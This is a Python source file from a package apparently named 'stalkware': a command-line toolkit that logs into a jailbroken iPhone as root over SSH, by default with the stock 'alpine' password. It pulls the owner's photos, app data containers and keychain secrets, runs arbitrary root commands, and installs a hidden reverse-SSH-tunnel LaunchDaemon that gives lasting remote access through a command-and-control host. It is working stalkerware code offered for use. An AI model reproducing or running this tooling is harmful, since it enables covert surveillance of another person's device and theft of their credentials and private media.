"""Operator-side toolkit for a jailbroken iPhone over SSH.

Preconditions: the device is jailbroken (checkm8/palera1n on A5-A11, or
Dopamine on A12-A16 up to ~iOS 16.6.x), and OpenSSH is installed. The default
jailbreak credentials are root:alpine — change them, or use a key.

Subcommands:
    info       device + jailbreak layout
    photos     pull DCIM (camera roll) to a local directory
    apps       list installed applications (bundle id, name, version)
    appdata    pull one app's data container by bundle id
    keychain   run a root keychain dumper and save its output
    pull       download an arbitrary remote file/dir
    shell      run a command as root and print output
    persist    install a reverse-SSH-tunnel LaunchDaemon for durable access
    unpersist  remove the tunnel LaunchDaemon

Examples:
    python -m stalkware.ios.ssh_toolkit --host 192.168.1.23 info
    python -m stalkware.ios.ssh_toolkit --host 192.168.1.23 photos --dest ./roll
    python -m stalkware.ios.ssh_toolkit --host 192.168.1.23 apps --json
    python -m stalkware.ios.ssh_toolkit --host 192.168.1.23 keychain
    python -m stalkware.ios.ssh_toolkit --host 192.168.1.23 persist \
        --tunnel-host c2.example.net --tunnel-user tunnel --remote-port 2222
"""

import argparse
import getpass
import json
import os
import plistlib
import posixpath
import stat as statmod
import sys
import time

try:
    import paramiko
except ImportError:  # pragma: no cover
    paramiko = None

DCIM = "/var/mobile/Media/DCIM"
BUNDLE_DIR = "/var/mobile/Containers/Bundle/Application"
DATA_DIR = "/var/mobile/Containers/Data/Application"
SYS_VERSION = "/System/Library/CoreServices/SystemVersion.plist"
PHOTO_EXTS = ("jpg", "jpeg", "heic", "png", "mov", "mp4", "heif")

TUNNEL_LABEL = "com.stalkware.tunnel"
TUNNEL_KEY = "/var/root/.ssh/tunnel_key"


# ---------------------------------------------------------------------------
# connection + primitives
# ---------------------------------------------------------------------------
def connect(args) -> "paramiko.SSHClient":
    if paramiko is None:
        raise SystemExit("paramiko is required: pip install paramiko")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    password = args.password
    if password is None and not args.key and not args.askpass:
        password = "alpine"
    if args.askpass:
        password = getpass.getpass(f"{args.user}@{args.host} password: ")

    client.connect(
        args.host,
        port=args.port,
        username=args.user,
        password=password,
        key_filename=os.path.expanduser(args.key) if args.key else None,
        timeout=args.timeout,
        banner_timeout=args.timeout,
        auth_timeout=args.timeout,
        look_for_keys=not args.password and not args.key,
        allow_agent=False,
    )
    return client


def run(client, cmd: str, timeout: float = 60.0):
    stdin, stdout, stderr = client.exec_command(cmd, timeout=timeout)
    out = stdout.read().decode("utf-8", "replace")
    err = stderr.read().decode("utf-8", "replace")
    rc = stdout.channel.recv_exit_status()
    return rc, out, err


def run_bytes(client, cmd: str, timeout: float = 300.0) -> bytes:
    stdin, stdout, stderr = client.exec_command(cmd, timeout=timeout)
    data = stdout.read()
    stdout.channel.recv_exit_status()
    return data


def detect_layout(client) -> dict:
    rc, out, _ = run(client, "test -d /var/jb && echo rootless || echo rootful")
    rootless = "rootless" in out
    prefix = "/var/jb" if rootless else ""
    return {
        "rootless": rootless,
        "bin_dir": prefix + "/usr/bin",
        "local_bin": prefix + "/usr/local/bin",
        "launch_daemons": prefix + "/Library/LaunchDaemons",
    }


# ---------------------------------------------------------------------------
# sftp helpers
# ---------------------------------------------------------------------------
def sftp_read(sftp, path: str) -> bytes:
    with sftp.open(path, "rb") as f:
        return f.read()


def sftp_plist(sftp, path: str) -> dict:
    return plistlib.loads(sftp_read(sftp, path))


def sftp_write(sftp, path: str, data: bytes) -> None:
    with sftp.open(path, "wb") as f:
        f.write(data)


def get_recursive(sftp, remote: str, local: str, progress=True) -> int:
    os.makedirs(local, exist_ok=True)
    count = 0
    for entry in sftp.listdir_attr(remote):
        rpath = posixpath.join(remote, entry.filename)
        lpath = os.path.join(local, entry.filename)
        if statmod.S_ISDIR(entry.st_mode):
            count += get_recursive(sftp, rpath, lpath, progress)
        elif statmod.S_ISREG(entry.st_mode):
            sftp.get(rpath, lpath)
            count += 1
            if progress and count % 50 == 0:
                print(f"  ... {count} files", file=sys.stderr)
    return count


def download_file(sftp, remote: str, local: str) -> int:
    os.makedirs(os.path.dirname(os.path.abspath(local)), exist_ok=True)
    sftp.get(remote, local)
    return os.path.getsize(local)


# ---------------------------------------------------------------------------
# subcommands
# ---------------------------------------------------------------------------
def cmd_info(client, args):
    layout = detect_layout(client)
    info = {
        "host": args.host,
        "uname": run(client, "uname -a")[1].strip(),
        "machine": run(client, "sysctl -n hw.machine 2>/dev/null")[1].strip(),
        "model": run(client, "sysctl -n hw.model 2>/dev/null")[1].strip(),
    }
    sftp = client.open_sftp()
    try:
        try:
            ver = sftp_plist(sftp, SYS_VERSION)
            info["product_name"] = ver.get("ProductName")
            info["product_version"] = ver.get("ProductVersion")
            info["build"] = ver.get("ProductBuildVersion")
        except OSError:
            pass
    finally:
        sftp.close()
    info.update({
        "rootless_jailbreak": layout["rootless"],
        "localhost_ip": run(client, "ipconfig getifaddr en0 2>/dev/null || "
                                    "ipconfig getifaddr en1 2>/dev/null")[1].strip(),
    })
    for key, value in info.items():
        print(f"  {key:20} {value}")
    return 0


def cmd_photos(client, args):
    cond = " -o ".join(f"-iname '*.{ext}'" for ext in PHOTO_EXTS)
    cmd = f"find {DCIM} -type f \\( {cond} \\) -print0"
    raw = run_bytes(client, cmd, timeout=600)
    paths = [p for p in raw.split(b"\x00") if p]
    paths = [p.decode("utf-8", "replace") for p in paths]
    print(f"  found {len(paths)} media files")

    if args.list:
        for p in paths:
            print(p)
        return 0

    if not args.dest:
        print("  pass --dest DIR to download, or --list to only list", file=sys.stderr)
        return 2

    if args.limit:
        paths = paths[: args.limit]

    sftp = client.open_sftp()
    downloaded = 0
    try:
        for i, remote in enumerate(paths, 1):
            rel = remote[len(DCIM):].lstrip("/")
            local = os.path.join(args.dest, *rel.split("/"))
            try:
                download_file(sftp, remote, local)
                downloaded += 1
            except OSError as exc:
                print(f"  [!] {remote}: {exc}", file=sys.stderr)
            if i % 25 == 0 or i == len(paths):
                print(f"  {i}/{len(paths)}", file=sys.stderr)
    finally:
        sftp.close()
    print(f"  downloaded {downloaded} files -> {args.dest}")
    return 0


def list_apps(sftp) -> list:
    apps = []
    try:
        uuids = sftp.listdir(BUNDLE_DIR)
    except OSError:
        return apps
    for uuid in uuids:
        appdir = posixpath.join(BUNDLE_DIR, uuid)
        try:
            names = sftp.listdir(appdir)
        except OSError:
            continue
        for name in names:
            if not name.endswith(".app"):
                continue
            info_path = posixpath.join(appdir, name, "Info.plist")
            try:
                info = sftp_plist(sftp, info_path)
            except (OSError, plistlib.InvalidFileException, ValueError):
                continue
            apps.append({
                "bundle_id": info.get("CFBundleIdentifier", "?"),
                "name": info.get("CFBundleDisplayName") or info.get("CFBundleName", "?"),
                "version": info.get("CFBundleShortVersionString", "?"),
                "bundle_path": posixpath.join(appdir, name),
            })
    apps.sort(key=lambda a: str(a["name"]).lower())
    return apps


def cmd_apps(client, args):
    sftp = client.open_sftp()
    try:
        apps = list_apps(sftp)
    finally:
        sftp.close()
    if args.json:
        print(json.dumps(apps, indent=2))
        return 0
    print(f"  {len(apps)} applications")
    print(f"  {'BUNDLE ID':<45} {'VERSION':<10} NAME")
    for app in apps:
        print(f"  {app['bundle_id']:<45} {app['version']:<10} {app['name']}")
    return 0


def map_data_containers(sftp) -> dict:
    """bundle_id -> data container path, via each container's MCM metadata."""
    mapping = {}
    try:
        uuids = sftp.listdir(DATA_DIR)
    except OSError:
        return mapping
    for uuid in uuids:
        meta = posixpath.join(DATA_DIR, uuid, ".com.apple.mobile_container_manager.metadata.plist")
        try:
            m = sftp_plist(sftp, meta)
        except (OSError, plistlib.InvalidFileException, ValueError):
            continue
        bid = m.get("MCMMetadataIdentifier")
        if bid:
            mapping[bid] = posixpath.join(DATA_DIR, uuid)
    return mapping


def cmd_appdata(client, args):
    sftp = client.open_sftp()
    try:
        mapping = map_data_containers(sftp)
        if args.bundle_id not in mapping:
            close = [b for b in mapping if args.bundle_id.lower() in b.lower()]
            print(f"  no data container for {args.bundle_id}", file=sys.stderr)
            if close:
                print("  close matches:", ", ".join(close[:10]), file=sys.stderr)
            return 1
        remote = mapping[args.bundle_id]
        dest = args.dest or os.path.join("appdata", args.bundle_id)
        print(f"  {args.bundle_id} -> {remote}")
        count = get_recursive(sftp, remote, dest)
    finally:
        sftp.close()
    print(f"  downloaded {count} files -> {dest}")
    return 0


def cmd_keychain(client, args):
    layout = detect_layout(client)
    if args.dumper:
        remote_bin = posixpath.join(layout["local_bin"], "keychain_dumper")
        run(client, f"mkdir -p '{layout['local_bin']}'")
        sftp = client.open_sftp()
        try:
            sftp.put(args.dumper, remote_bin)
        finally:
            sftp.close()
        run(client, f"chmod 755 '{remote_bin}'")
        print(f"  pushed dumper -> {remote_bin}")

    candidates = [
        posixpath.join(layout["local_bin"], "keychain_dumper"),
        posixpath.join(layout["bin_dir"], "keychain_dumper"),
        posixpath.join(layout["bin_dir"], "keychain_dump"),
        "/usr/bin/keychain_dumper",
        "/usr/local/bin/keychain_dumper",
    ]
    found = None
    for candidate in candidates:
        rc, out, _ = run(client, f"test -x '{candidate}' && echo yes")
        if "yes" in out:
            found = candidate
            break

    if not found:
        print("  no keychain dumper on device.", file=sys.stderr)
        print("  install one (Cydia: 'keychain_dumper') or pass --dumper /path/to/binary,",
              file=sys.stderr)
        print("  or pull /var/Keychains/keychain-2.db for offline work.", file=sys.stderr)
        return 1

    print(f"  running {found} (root)")
    rc, out, err = run(client, f"'{found}'", timeout=120)
    if not out.strip():
        rc, out, err = run(client, f"'{found}' -a", timeout=120)

    dest = args.dest or f"keychain_{args.host}.txt"
    with open(dest, "wb") as f:
        f.write(out.encode("utf-8", "replace"))
    if err.strip():
        print(f"  stderr: {err.strip()[:400]}", file=sys.stderr)
    print(f"  saved {len(out)} bytes -> {dest}")
    return 0


def cmd_pull(client, args):
    sftp = client.open_sftp()
    try:
        attrs = sftp.stat(args.remote)
        if statmod.S_ISDIR(attrs.st_mode):
            dest = args.dest or os.path.basename(args.remote.rstrip("/"))
            count = get_recursive(sftp, args.remote, dest)
            print(f"  downloaded {count} files -> {dest}")
        else:
            dest = args.dest or os.path.basename(args.remote)
            n = download_file(sftp, args.remote, dest)
            print(f"  downloaded {n} bytes -> {dest}")
    finally:
        sftp.close()
    return 0


def cmd_shell(client, args):
    rc, out, err = run(client, args.command, timeout=args.timeout)
    sys.stdout.write(out)
    if err:
        sys.stderr.write(err)
    print(f"\n  [rc={rc}]")
    return rc


def _tunnel_script(layout, tunnel_host, tunnel_port, tunnel_user, remote_port) -> str:
    return (
        "#!/bin/sh\n"
        "exec /usr/bin/ssh -N -T \\\n"
        "  -o ServerAliveInterval=30 \\\n"
        "  -o ServerAliveCountMax=3 \\\n"
        "  -o ExitOnForwardFailure=yes \\\n"
        "  -o StrictHostKeyChecking=accept-new \\\n"
        f"  -i {TUNNEL_KEY} \\\n"
        f"  -R {remote_port}:localhost:22 \\\n"
        f"  -p {tunnel_port} {tunnel_user}@{tunnel_host}\n"
    )


def cmd_persist(client, args):
    layout = detect_layout(client)
    script_path = posixpath.join(layout["local_bin"], "sw_tunnel.sh")
    plist_path = posixpath.join(layout["launch_daemons"], TUNNEL_LABEL + ".plist")

    # 1. ensure a tunnel key exists
    run(client, "mkdir -p /var/root/.ssh && chmod 700 /var/root/.ssh")
    rc, out, _ = run(client, f"test -f {TUNNEL_KEY} && echo exists")
    if "exists" not in out:
        rc, out, err = run(client, f"ssh-keygen -t ed25519 -N '' -f {TUNNEL_KEY} -q")
        if rc != 0:
            print(f"  ssh-keygen failed: {err}", file=sys.stderr)
            return 1
    _, pubkey, _ = run(client, f"cat {TUNNEL_KEY}.pub")

    # 2. write the tunnel script
    run(client, f"mkdir -p '{layout['local_bin']}' '{layout['launch_daemons']}'")
    script = _tunnel_script(layout, args.tunnel_host, args.tunnel_port,
                            args.tunnel_user, args.remote_port)
    sftp = client.open_sftp()
    try:
        sftp_write(sftp, script_path, script.encode())
        run(client, f"chmod 755 '{script_path}'")

        # 3. write the LaunchDaemon
        plist = {
            "Label": TUNNEL_LABEL,
            "ProgramArguments": ["/bin/sh", script_path],
            "RunAtLoad": True,
            "KeepAlive": True,
            "ThrottleInterval": 10,
            "StandardOutPath": "/var/log/sw_tunnel.log",
            "StandardErrorPath": "/var/log/sw_tunnel.log",
        }
        sftp_write(sftp, plist_path, plistlib.dumps(plist, fmt=plistlib.FMT_XML))
        run(client, f"chmod 644 '{plist_path}'")
    finally:
        sftp.close()

    # 4. load it (old + new launchctl both accept load -w)
    run(client, f"launchctl unload '{plist_path}' 2>/dev/null")
    rc, out, err = run(client, f"launchctl load -w '{plist_path}'")
    print(f"  installed {plist_path}")
    print("  add this public key to the tunnel host's ~/.ssh/authorized_keys:")
    print()
    print(pubkey.strip())
    print()
    print(f"  then on your server: ssh -p {args.remote_port} root@127.0.0.1")
    if rc != 0:
        print(f"  launchctl warning: {err.strip()}", file=sys.stderr)
    return 0


def cmd_unpersist(client, args):
    layout = detect_layout(client)
    script_path = posixpath.join(layout["local_bin"], "sw_tunnel.sh")
    plist_path = posixpath.join(layout["launch_daemons"], TUNNEL_LABEL + ".plist")
    run(client, f"launchctl unload '{plist_path}' 2>/dev/null")
    run(client, f"rm -f '{plist_path}' '{script_path}'")
    print("  tunnel removed (key at %s kept)" % TUNNEL_KEY)
    return 0


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(prog="stalkware.ios.ssh_toolkit")
    parser.add_argument("--host", required=True, help="device IP or hostname")
    parser.add_argument("--port", type=int, default=22)
    parser.add_argument("--user", default="root")
    parser.add_argument("--password", default=None, help="default: alpine")
    parser.add_argument("--key", default=None, help="private key path")
    parser.add_argument("--askpass", action="store_true")
    parser.add_argument("--timeout", type=float, default=20.0)

    sub = parser.add_subparsers(dest="cmd", required=True)

    sub.add_parser("info", help="device and jailbreak info")

    p_photos = sub.add_parser("photos", help="pull DCIM media")
    p_photos.add_argument("--dest", default=None)
    p_photos.add_argument("--list", action="store_true")
    p_photos.add_argument("--limit", type=int, default=0)

    p_apps = sub.add_parser("apps", help="list installed apps")
    p_apps.add_argument("--json", action="store_true")

    p_appdata = sub.add_parser("appdata", help="pull an app data container")
    p_appdata.add_argument("bundle_id")
    p_appdata.add_argument("--dest", default=None)

    p_key = sub.add_parser("keychain", help="dump keychain")
    p_key.add_argument("--dumper", default=None, help="local keychain_dumper binary to push")
    p_key.add_argument("--dest", default=None)

    p_pull = sub.add_parser("pull", help="download arbitrary path")
    p_pull.add_argument("remote")
    p_pull.add_argument("--dest", default=None)

    p_shell = sub.add_parser("shell", help="run a command as root")
    p_shell.add_argument("command")

    p_persist = sub.add_parser("persist", help="install reverse-SSH tunnel daemon")
    p_persist.add_argument("--tunnel-host", required=True)
    p_persist.add_argument("--tunnel-port", type=int, default=22)
    p_persist.add_argument("--tunnel-user", default="tunnel")
    p_persist.add_argument("--remote-port", type=int, default=2222)

    sub.add_parser("unpersist", help="remove tunnel daemon")

    return parser


HANDLERS = {
    "info": cmd_info,
    "photos": cmd_photos,
    "apps": cmd_apps,
    "appdata": cmd_appdata,
    "keychain": cmd_keychain,
    "pull": cmd_pull,
    "shell": cmd_shell,
    "persist": cmd_persist,
    "unpersist": cmd_unpersist,
}


def main(argv=None) -> int:
    args = build_parser().parse_args(argv)
    client = connect(args)
    try:
        return HANDLERS[args.cmd](client, args)
    finally:
        client.close()


if __name__ == "__main__":
    raise SystemExit(main())
